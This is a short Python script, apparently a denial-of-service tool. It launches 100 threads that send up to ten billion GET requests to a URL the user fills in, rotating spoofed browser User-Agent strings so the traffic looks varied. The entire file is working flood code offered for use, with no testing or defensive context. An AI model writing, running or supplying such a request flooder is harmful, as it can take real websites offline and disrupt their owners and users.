import threading
import requests
import random
 
url = "https://" #put th desired url here
user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)",
    "Mozilla/5.0 (X11; Linux x86_64)",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X)",
    "Mozilla/5.0 (iPad; CPU OS 14_0 like Mac OS X)",
    "Mozilla/5.0 (Android 10; Mobile; rv:81.0)",
]
 
total_requests = 10000000000
num_threads = 100
counter = 0
counter_lock = threading.Lock()
 
def send_requests():
    global counter
    session = requests.Session()
    while True:
        with counter_lock:
            if counter >= total_requests:
                break
            counter += 1
            current = counter
        try:
            headers = {
                "User-Agent": random.choice(user_agents),
                "Accept": "*/*",
                "Connection": "keep-alive"
            }
            response = session.get(url, headers=headers, timeout=5)
            print(f"Request {current}: Status {response.status_code}")
        except Exception as e:
            print(f"Request {current}: Error: {e}")
 
threads = []
for i in range(num_threads):
    t = threading.Thread(target=send_requests)
    t.daemon = True
    t.start()
    threads.append(t)
 
for t in threads:
    t.join()
